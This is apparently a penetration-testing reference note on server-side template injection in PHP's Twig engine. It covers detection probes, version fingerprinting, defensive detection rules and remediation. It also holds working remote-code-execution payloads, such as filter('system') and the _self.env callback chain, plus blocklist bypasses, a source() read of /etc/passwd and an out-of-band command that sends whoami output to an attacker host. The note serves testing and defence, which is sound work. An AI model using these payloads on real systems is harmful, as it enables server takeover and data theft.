# SSTI in Twig

Twig is the PHP engine most likely to be behind a `{{7*7}}` that returns `49`, and telling it apart from Jinja2 — then picking a gadget that matches its major version — is the whole game.

> [!warning] Authorised use only
> The payloads below invoke PHP's command-execution functions on the target server. Use them only against systems you own or have explicit written authorisation to test, and prefer a harmless proof (`id`, an out-of-band callback) over an interactive shell.

> [!note] Payload provenance
> Twig was **not installed on the authoring host** (`php -r 'echo class_exists("Twig\\Environment");'` returned false), so unlike the Jinja2 note these payloads were not executed locally. They are quoted from the Twig project documentation, the Twig `CHANGELOG`, and PayloadsAllTheThings. The **version facts** below are quoted directly from the upstream `CHANGELOG` and are reliable; treat any individual payload as version- and configuration-dependent until you have confirmed it on the target.

---

## Overview

Twig ships as the default template engine for **Symfony**, and is used by **Drupal 8+**, **Craft CMS**, **Grav**, **Bolt**, **Shopware 6**, and **October CMS**, among others. As with every engine, the bug is never Twig — it is an application that compiles user input as template *source*:

```php
<?php
// VULNERABLE: user input concatenated into the template source
$twig = new \Twig\Environment(new \Twig\Loader\ArrayLoader());
echo $twig->createTemplate("Hello " . $_GET['name'])->render();

// VULNERABLE: the StringLoaderExtension function, given user input
// {{ include(template_from_string(user_supplied)) }}

// SAFE: fixed template source, input bound as context data
echo $twig->createTemplate("Hello {{ name }}")->render(['name' => $_GET['name']]);
```

The other common route is a product feature: CMS platforms that let editors write Twig for e-mail bodies, invoice layouts, or "custom blocks" hand the template compiler to any user who reaches that admin screen. That is SSTI by design, and the only control is the sandbox.

---

## Syntax that proves evaluation

Twig borrows Jinja2's delimiters — `{{ expression }}`, `{% statement %}`, `{# comment #}` — so the delimiter alone tells you nothing. Three probes do:

```twig
{{7*7}}                {# -> 49        : an expression was evaluated              #}
{{7*'7'}}              {# -> 49        : PHP numeric coercion, NOT 7777777         #}
{{'a'~'b'}}            {# -> ab        : Twig uses ~ too, so this does NOT split   #}
                       {#                Twig from Jinja2 — do not rely on it      #}
```

`{{7*'7'}}` is the decisive probe. Python's `int * str` repeats the string, so Jinja2 answers `7777777`; PHP coerces `'7'` to the integer `7`, so Twig answers `49`. See [[Detecting-SSTI]] for the full decision flow.

Two more Twig-specific confirmations, both harmless:

```twig
{{_self}}                       {# Twig >= 2.0: the current template NAME (a string) #}
                                {# Twig 1.x:    a Twig_Template OBJECT               #}
{{ constant('PHP_VERSION') }}   {# core Twig function -> e.g. 8.4.22                 #}
```

`constant()` is part of Twig's core extension, so a returned PHP version string simultaneously proves the engine, proves the host language, and gives you the PHP version — all without touching a dangerous function.

Breaking out of a **code context** (where your input is already inside an expression):

```http
GET /profile?nick=%7D%7D%7B%7B7*7%7D%7D%7B%7B HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

Welcome back, 49
```

---

## Worked example — Symfony-style plaintext context

Step 1 — confirm evaluation and language:

```http
GET /greet?name=%7B%7B7*7%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 8

Hello 49
```

Step 2 — disambiguate from Jinja2:

```http
GET /greet?name=%7B%7B7*%277%27%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 8

Hello 49
```

`49` rather than `7777777` rules out Jinja2 and puts you on this page.

Step 3 — fingerprint the major version before choosing a gadget:

```http
GET /greet?name=%7B%7B_self%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

Hello __string_template__a1b2c3
```

A **string** here means Twig 2.0 or later, and the `_self.env` gadget family is dead. An object representation means Twig 1.x, and the `_self.env` chain is the shortest path to execution.

---

## Object traversal to OS execution

### Twig 1.x — `_self.env` and the undefined-filter callback

In Twig 1.x, `_self` resolved to the compiled `Twig_Template` instance, whose `env` property is the `Twig_Environment`. That environment exposes `registerUndefinedFilterCallback()`, a hook meant for lazily resolving filters that were not registered. Point the hook at a PHP execution function, then ask for a "filter" whose name is your command:

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("passthru")}}{{_self.env.getFilter("id")}}
```

The mechanism matters: `getFilter("id")` fails to resolve `id`, calls the registered callback with the string `"id"`, and PHP therefore executes `system("id")`. `exec()` returns only the last output line, `system()` prints and returns the last line, `passthru()` streams raw output — pick according to how the response renders.

The same property is reachable through `setCache()` to write compiled templates to an attacker-chosen path, which is the classic Twig 1.x file-write primitive.

**This entire family was closed by Twig 2.0.0 (2017-01-05)**, whose changelog records: *"changed `_self` variable to return the current template name"*. If `{{_self}}` returns a string, stop here.

### Twig ≥ 2.10 — PHP callables through the collection filters

Twig 2.10.0 (2019-05-14) *"added `filter`, `map`, and `reduce` filters (and support for arrow functions)"*. These compile to PHP's `array_filter`, `array_map`, and `array_reduce`, which accept any PHP *callable* — including a plain function-name string:

```twig
{{['id']|filter('system')}}        {# array_filter(['id'], 'system')  -> system('id') #}
{{['id']|map('system')|join}}      {# array_map('system', ['id'])     -> system('id') #}
{{['id']|filter('passthru')}}
{{['id']|filter('exec')}}
{{['whoami']|map('shell_exec')|join}}
```

`filter` is the more reliable of the two because `array_filter` calls the callback for its truthiness and discards the result, so the command runs even when the return value is not rendered. `map` keeps the return value, so `|join` is needed to print it.

```twig
{{['id',1]|sort('system')}}
```

`sort` with a custom comparator is the third variant. Twig 3.3.8 (2022-02-04) records a *"security issue when in a sandbox: the `sort` filter must require a Closure for the `arrow` parameter"* — that fix is precisely the closure of this gadget as a **sandbox escape**. Before 3.3.8 a sandboxed template could pass `'system'` as the comparator; after it, only a real `Closure` is accepted.

> [!note] One payload from the original reference that needs a caveat
> `{{'id'|filter('system')}}` — with a **string** rather than an array — is widely copied but unreliable: Twig's `filter` implementation expects an array or `Traversable` and will typically raise a runtime error on a bare string. Prefer the array forms `{{['id']|filter('system')}}` and `{{['id']|map('system')|join}}`.

### Symfony specifics

Symfony registers an `app` global (a `Symfony\Bridge\Twig\AppVariable`) that is an excellent non-destructive proof and a strong information leak:

```twig
{{ app.request }}
{{ app.request.server.all|join(',') }}   {# environment + server variables          #}
{{ app.user }}                            {# current authenticated user object        #}
{{ app.environment }}                     {# 'dev' or 'prod'                          #}
```

If `app.environment` returns `dev`, the Symfony profiler and debug toolbar are usually reachable too, which often makes further template work unnecessary. Symfony deployments were also the origin of the `{{['id']|filter('passthru')}}` variant, which suits Symfony's output buffering.

### File read via `source()`

`source()` is a core Twig function that reads a file **through the configured loader**:

```twig
{{ source('config/packages/framework.yaml') }}
{{ source('../../../../etc/passwd', true) }}   {# second arg: ignore missing file #}
```

With `FilesystemLoader` this is normally confined to configured template directories. Twig 3.4.3 (2022-09-28) fixed *"a security issue on filesystem loader (possibility to load a template outside a configured directory)"* — on versions before that fix, traversal out of the template root is the documented behaviour to test for.

### Debug output

If `\Twig\Extension\DebugExtension` is enabled (default in Symfony's `dev` environment, and in Drupal with `twig.config: debug: true`):

```twig
{{ dump() }}          {# dumps the entire template context                 #}
{{ dump(_context) }}
{{ dump(app) }}
```

This alone frequently yields credentials, tokens, and internal object graphs without any execution primitive.

---

## Filter and character bypasses

Twig's expression language gives several ways to construct a blocklisted token at render time:

```twig
{{ ['id']|filter('sys' ~ 'tem') }}                {# ~ concatenation                    #}
{{ ['id']|filter(('sys','tem')|join) }}           {# built from an array, no operator    #}
{% set f = 'system' %}{{ ['id']|filter(f) }}      {# staged in a variable                #}
{{ ['id']|filter('SYSTEM'|lower) }}               {# case-folded at render time          #}
{{ attribute(_context, 'app') }}                  {# dynamic attribute access            #}
```

`attribute(object, method, arguments)` is core Twig and is the general-purpose replacement for the dot operator when `.` is filtered. Note that `constant()`, `source()`, and `include()` are all *functions* rather than filters, so a filter-only blocklist misses them entirely.

---

## Version and configuration differences

| Twig version / setting | Consequence for exploitation |
| --- | --- |
| Twig 1.x | `_self` is the template object → `_self.env.registerUndefinedFilterCallback()` / `getFilter()` gives execution, and `_self.env.setCache()` gives an arbitrary file write. |
| **Twig 2.0.0** (2017-01-05) | Changelog: *"changed `_self` variable to return the current template name"*. Kills the entire `_self.env` family. |
| **Twig 2.10.0** (2019-05-14) | Changelog: *"added `filter`, `map`, and `reduce` filters (and support for arrow functions)"*. Introduces the PHP-callable gadgets that replaced `_self.env`. |
| **Twig 3.3.8** (2022-02-04) | Changelog: *"Fix a security issue when in a sandbox: the `sort` filter must require a Closure for the `arrow` parameter"*. Closes `\|sort('system')` as a sandbox escape. |
| **Twig 3.4.3** (2022-09-28) | Changelog: *"Fix a security issue on filesystem loader (possibility to load a template outside a configured directory)"*. Constrains `source()`/`include()` traversal. |
| **Twig 3.9.0** (2024-04-16) | Adds `SourcePolicyInterface`, allowing the sandbox to be enabled per template source rather than globally. |
| **Twig 3.29.0** | Adds `Twig\Sandbox\Sandbox` and marks `SandboxExtension` internal; the `sandboxed` argument of `include()` is deprecated in its favour. |
| `SandboxExtension` enabled | A `SecurityPolicy` allow-lists tags, filters, functions, methods, and properties. `filter`/`map` are usually not on the list; when they are, the pre-3.3.8 `sort` trick is the documented bypass. See [[SSTI-Sandbox-Escapes]]. |
| PHP `disable_functions` | Blocks `system`, `exec`, `passthru`, `shell_exec` at the interpreter level. Fall back to information disclosure (`app`, `dump()`, `source()`) or to file-write primitives. |

---

## Impact

| Outcome | How it is reached | Typical severity |
| --- | --- | --- |
| Remote code execution as the web user | `_self.env` callback (1.x) or `\|filter('system')` (≥2.10) | Critical |
| Arbitrary file read | `{{ source('...') }}`, especially pre-3.4.3 loaders | High |
| Arbitrary file write / webshell | `_self.env.setCache()` on 1.x; `system()` redirect on any version | Critical |
| Configuration and credential disclosure | `{{ dump(_context) }}`, `{{ app.request.server.all }}` | High |
| Framework and version disclosure | `{{ constant('PHP_VERSION') }}`, `{{ app.environment }}` | Low — but it drives every later choice |
| Internal network access | Outbound requests from the renderer; pivots into [[Server-Side-Request-Forgery]] | Medium–High |

---

## Detection

**Offensive.** Probe every reflected sink with `{{7*7}}`, then `{{7*'7'}}` to separate Twig from Jinja2, then `{{_self}}` to fix the major version, then `{{ constant('PHP_VERSION') }}` as a harmless execution proof. Only then select a gadget. When output is not reflected, use an out-of-band callback:

```twig
{{['nslookup $(whoami).ATTACKER.oast.site']|filter('system')}}
```

**Defensive.** Instrument for the following:

- Log lines containing `Twig\Error\SyntaxError`, `Twig\Error\RuntimeError`, `Twig_Error_Syntax` (the 1.x/2.x alias), `Unexpected token`, or a stack frame in `vendor/twig/twig/src/`. A syntax error means user input reached the compiler.
- Request data containing `_self.env`, `registerUndefinedFilterCallback`, `getFilter(`, `|filter(`, `|map(`, `|sort(`, `template_from_string`, `constant(`, `source(`, or `dump(`. None of these belong in user-submitted text.
- `Twig\Sandbox\SecurityError` / `SecurityNotAllowedFilterError` events — under a sandbox these are the highest-fidelity SSTI signal available, since a benign user never triggers one.
- Process telemetry: `php-fpm`, `apache2`, or `nginx` worker processes spawning `sh`, `bash`, `curl`, `wget`, or `nslookup`. Most PHP deployments should never fork a shell.
- Newly created `.php` files under the document root, and writes into the Twig cache directory from a request-handling process.

Static analysis is the cheapest win: grep for `createTemplate(`, `ArrayLoader` built from request data, `template_from_string`, and any string concatenation feeding a template argument. See [[Detecting-SSTI]] for the engine-agnostic methodology.

---

## Remediation

1. **Never concatenate user input into template source.** Compile a fixed template and pass user values as context: `$twig->createTemplate('Hello {{ name }}')->render(['name' => $input]);`. This is the only complete fix.
2. **Treat `createTemplate()`, `ArrayLoader`, and `template_from_string()` as dangerous APIs** and ban dynamic arguments to them in code review.
3. **Where user-authored templates are a product feature, enable the sandbox.** Configure a `SecurityPolicy` with strict allow-lists for tags, filters, functions, methods, and properties, and explicitly exclude `filter`, `map`, `reduce`, `sort`, `constant`, `source`, `include`, `dump`, and `attribute`. On Twig ≥ 3.29 use `Twig\Sandbox\Sandbox` rather than `SandboxExtension` directly; on ≥ 3.9 `SourcePolicyInterface` lets you sandbox only untrusted sources.
4. **Stay current.** The sandbox has had real security fixes (3.3.8, 3.4.3); running an unpatched Twig means running with known escapes.
5. **Disable `DebugExtension` and set `debug: false` in production.** `{{ dump() }}` turns a low-impact injection into a credential disclosure.
6. **Harden PHP.** Set `disable_functions` for `system`, `exec`, `passthru`, `shell_exec`, `proc_open`, and `popen` on hosts that never legitimately shell out, and keep `open_basedir` scoped to the application root.
7. **Run the renderer least-privileged and segmented** — a dedicated UID, a read-only document root, no write access to the Twig cache from the request path, and no egress except to declared dependencies.
8. **Keep secrets out of the template context** so that `{{ dump(_context) }}` and `{{ app.request.server.all }}` yield nothing worth having.

---

## References

- [Twig documentation](https://twig.symfony.com/doc/3.x/)
- [Twig `CHANGELOG` (3.x branch)](https://github.com/twigphp/Twig/blob/3.x/CHANGELOG)
- [Twig `CHANGELOG` (2.x branch)](https://github.com/twigphp/Twig/blob/2.x/CHANGELOG)
- [Twig documentation — Sandbox extension](https://twig.symfony.com/doc/3.x/api.html#sandbox-extension)
- [Twig documentation — `filter`, `map`, `reduce` filters](https://twig.symfony.com/doc/3.x/filters/filter.html)
- [Symfony documentation — Twig `app` global variable](https://symfony.com/doc/current/templates.html#the-app-global-variable)
- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings — Server Side Template Injection (Twig)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — hub note covering the SSTI class, the engine landscape, and every note in this folder.
- [[Detecting-SSTI]] — the probe-and-fingerprint methodology that gets you to "this is Twig, and this is its major version".
- [[SSTI-in-Jinja2]] — the Python engine with identical delimiters, separated from Twig by `{{7*'7'}}`.
- [[SSTI-in-Smarty]] — the other widely deployed PHP engine, reached when `{7*7}` rather than `{{7*7}}` evaluates.
- [[SSTI-Sandbox-Escapes]] — what to try when `SandboxExtension` blocks the filter gadgets.
- [[SSTI-Tooling]] — automating Twig detection and exploitation with SSTImap and tplmap.
- [[Code-Injection]] — the parent class; SSTI is code injection through a template compiler.
- [[OS-Command-Injection]] — the alternative route to the same shell when no template engine is involved.
- [[Server-Side-Request-Forgery]] — a common pivot once the renderer will issue outbound requests on demand.
- [[Burp-Suite]] — intercepting, URL-encoding, and replaying the probes above.
